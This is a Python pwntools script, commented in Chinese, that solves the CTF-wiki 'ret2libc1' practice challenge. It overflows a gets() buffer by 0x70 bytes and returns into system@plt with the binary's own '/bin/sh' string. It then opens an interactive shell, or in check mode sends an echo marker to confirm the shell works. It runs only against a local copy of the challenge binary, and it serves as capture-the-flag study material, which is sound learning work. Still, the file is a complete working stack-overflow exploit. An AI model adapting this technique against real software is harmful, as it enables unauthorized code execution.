#!/usr/bin/env python3
"""阶段 4（ret2libc1）：返回 libc/PLT 中的 system，并复用已有 "/bin/sh"。

题目来源：
    https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/stackoverflow/ret2libc/ret2libc1
    SHA-256: c5603c89e49279a685d515b16721a7a219e8c4b99884aa6ae1a7899619389344

关键常量来自本仓库 cases/ret2libc1/analysis.md 中的静态分析与 GDB 实测：
    - gets 缓冲区 s 位于 ebp-0x6c，返回地址在 0x70
    - system@plt = 0x08048460
    - "/bin/sh"  = 0x08048720（.rodata，程序自带）

i386 cdecl 调用约定：
    跳到 system@plt 时，[esp] 是 system 的返回地址，[esp+4] 是第一个参数。
    因此栈上依次放置：system@plt、占位返回地址、"/bin/sh" 地址。

本脚本只启动本地题目进程，不连接任何外部服务。
"""

from __future__ import annotations

import argparse
import sys
import time
from pathlib import Path

from pwn import ELF, context, p32, process

CASE_DIR = Path(__file__).resolve().parent
DEFAULT_TARGET = CASE_DIR / "target" / "ret2libc1"

BUF_TO_SAVED_EBP = 0x6C
RET_OFFSET = BUF_TO_SAVED_EBP + 4  # 0x70
SYSTEM_PLT = 0x08048460
BIN_SH = 0x08048720
FAKE_RET = 0xCCCCCCCC  # system 返回后的占位地址；shell 退出后进程可能崩溃


def build_payload() -> bytes:
    return b"A" * RET_OFFSET + p32(SYSTEM_PLT) + p32(FAKE_RET) + p32(BIN_SH)


def wait_for(io, needle: bytes, timeout: float, what: str) -> bool:
    try:
        data = io.recvuntil(needle, timeout=timeout)
    except EOFError:
        print(f"[!] 进程在等待{what}时意外结束（EOF）", file=sys.stderr)
        return False
    except Exception as exc:
        print(f"[!] 等待{what}时出错：{exc}", file=sys.stderr)
        return False
    if needle not in data:
        print(f"[!] 等待{what}超时（{timeout}s）", file=sys.stderr)
        return False
    return True


def run_check(io, timeout: float, delay: float) -> bool:
    """向 system("/bin/sh") 启动的 shell 发送命令并核对输出。"""
    marker = b"STAGE4_LIBC1_OK_42"
    time.sleep(delay)  # 等待 gets 消费 payload、system 进入 shell
    try:
        io.sendline(b"echo STAGE4_LIBC1_OK_$((40 + 2))")
    except (EOFError, OSError) as exc:
        print(f"[!] 发送验证命令失败（进程可能已退出）：{exc}", file=sys.stderr)
        return False
    except Exception as exc:
        print(f"[!] 发送验证命令时出错：{exc}", file=sys.stderr)
        return False
    try:
        out = io.recvuntil(marker, timeout=timeout)
    except EOFError:
        print("[!] shell 在返回标记前结束（EOF）", file=sys.stderr)
        return False
    except Exception as exc:
        print(f"[!] 读取 shell 输出时出错：{exc}", file=sys.stderr)
        return False
    if marker not in out:
        print(f"[!] 未在 {timeout}s 内看到 {marker.decode()}", file=sys.stderr)
        return False
    try:
        io.sendline(b"exit")
    except Exception:
        pass
    return True


def main() -> int:
    parser = argparse.ArgumentParser(description="ret2libc1 本地复现（阶段 4）")
    parser.add_argument(
        "--target",
        type=Path,
        default=DEFAULT_TARGET,
        help=f"题目二进制路径（默认：{DEFAULT_TARGET}）",
    )
    parser.add_argument("--check", action="store_true", help="非交互验证")
    parser.add_argument("--timeout", type=float, default=5.0, help="接收超时秒数")
    parser.add_argument(
        "--delay", type=float, default=0.3, help="发送验证命令前的等待秒数"
    )
    args = parser.parse_args()

    target = args.target.resolve()
    if not target.is_file():
        print(f"[!] 未找到题目文件：{target}", file=sys.stderr)
        print("[!] 请按 analysis.md 获取并校验题目。", file=sys.stderr)
        return 2

    try:
        context.binary = ELF(str(target), checksec=False)
    except Exception as exc:
        print(f"[!] 无法解析 ELF：{exc}", file=sys.stderr)
        return 2
    context.log_level = "info"
    if context.binary.arch != "i386":
        print(f"[!] 预期 i386，实际为 {context.binary.arch}", file=sys.stderr)
        return 2

    payload = build_payload()
    print(f"[*] payload 长度：{len(payload)} 字节")
    print(
        f"[*] system@plt={SYSTEM_PLT:#x}, /bin/sh={BIN_SH:#x}, "
        f"offset={RET_OFFSET:#x}"
    )

    try:
        io = process([str(target)])
    except Exception as exc:
        print(f"[!] 启动本地题目进程失败：{exc}", file=sys.stderr)
        return 1

    try:
        if not wait_for(io, b"RET2LIBC >_<", args.timeout, "题目 banner"):
            return 1
        try:
            io.sendline(payload)
        except (EOFError, OSError) as exc:
            print(f"[!] 发送 payload 失败（进程可能已退出）：{exc}", file=sys.stderr)
            return 1

        if args.check:
            if run_check(io, args.timeout, args.delay):
                print("[+] 验证通过：system('/bin/sh') 执行了 echo STAGE4_LIBC1_OK_42")
                return 0
            print("[!] 验证失败：未确认 system('/bin/sh') 成功", file=sys.stderr)
            return 1

        io.interactive()
        return 0
    finally:
        io.close()


if __name__ == "__main__":
    raise SystemExit(main())
